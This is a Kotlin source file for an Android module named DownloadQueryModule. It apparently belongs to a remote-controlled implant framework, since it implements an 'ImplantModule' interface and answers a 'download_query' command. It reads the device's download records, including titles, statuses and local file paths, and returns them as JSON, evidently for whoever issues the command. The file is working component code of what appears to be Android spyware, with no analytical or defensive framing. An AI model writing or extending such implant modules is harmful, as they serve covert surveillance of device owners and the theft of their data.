package com.platform.agent.modules

import android.app.DownloadManager
import android.content.Context
import org.json.JSONArray
import org.json.JSONObject

object DownloadQueryModule : ImplantModule {
    override val commandName = "download_query"

    override fun execute(context: Context, params: JSONObject): JSONObject {
        return try {
            val dm = context.getSystemService(Context.DOWNLOAD_SERVICE) as DownloadManager
            val q = DownloadManager.Query()
            if (params.has("download_id")) {
                q.setFilterById(params.optLong("download_id"))
            }
            val arr = JSONArray()
            dm.query(q)?.use { c ->
                val iId = c.getColumnIndex(DownloadManager.COLUMN_ID)
                val iStatus = c.getColumnIndex(DownloadManager.COLUMN_STATUS)
                val iReason = c.getColumnIndex(DownloadManager.COLUMN_REASON)
                val iTitle = c.getColumnIndex(DownloadManager.COLUMN_TITLE)
                val iLocal = c.getColumnIndex(DownloadManager.COLUMN_LOCAL_URI)
                val iBytes = c.getColumnIndex(DownloadManager.COLUMN_BYTES_DOWNLOADED_SO_FAR)
                val iTotal = c.getColumnIndex(DownloadManager.COLUMN_TOTAL_SIZE_BYTES)
                var n = 0
                val limit = params.optInt("limit", 30).coerceIn(1, 100)
                while (c.moveToNext() && n < limit) {
                    val status = if (iStatus >= 0) c.getInt(iStatus) else -1
                    arr.put(
                        JSONObject()
                            .put("id", if (iId >= 0) c.getLong(iId) else 0)
                            .put("status", statusName(status))
                            .put("status_code", status)
                            .put("reason", if (iReason >= 0) c.getInt(iReason) else 0)
                            .put("title", if (iTitle >= 0) c.getString(iTitle) ?: "" else "")
                            .put("local_uri", if (iLocal >= 0) c.getString(iLocal) ?: "" else "")
                            .put("bytes", if (iBytes >= 0) c.getLong(iBytes) else 0)
                            .put("total", if (iTotal >= 0) c.getLong(iTotal) else 0)
                    )
                    n++
                }
            }
            JSONObject().put("ok", true).put("count", arr.length()).put("downloads", arr)
        } catch (ex: Exception) {
            JSONObject().put("ok", false).put("error", ex.message ?: "download_query_failed")
        }
    }

    private fun statusName(s: Int) = when (s) {
        DownloadManager.STATUS_PENDING -> "pending"
        DownloadManager.STATUS_RUNNING -> "running"
        DownloadManager.STATUS_PAUSED -> "paused"
        DownloadManager.STATUS_SUCCESSFUL -> "successful"
        DownloadManager.STATUS_FAILED -> "failed"
        else -> "unknown"
    }
}
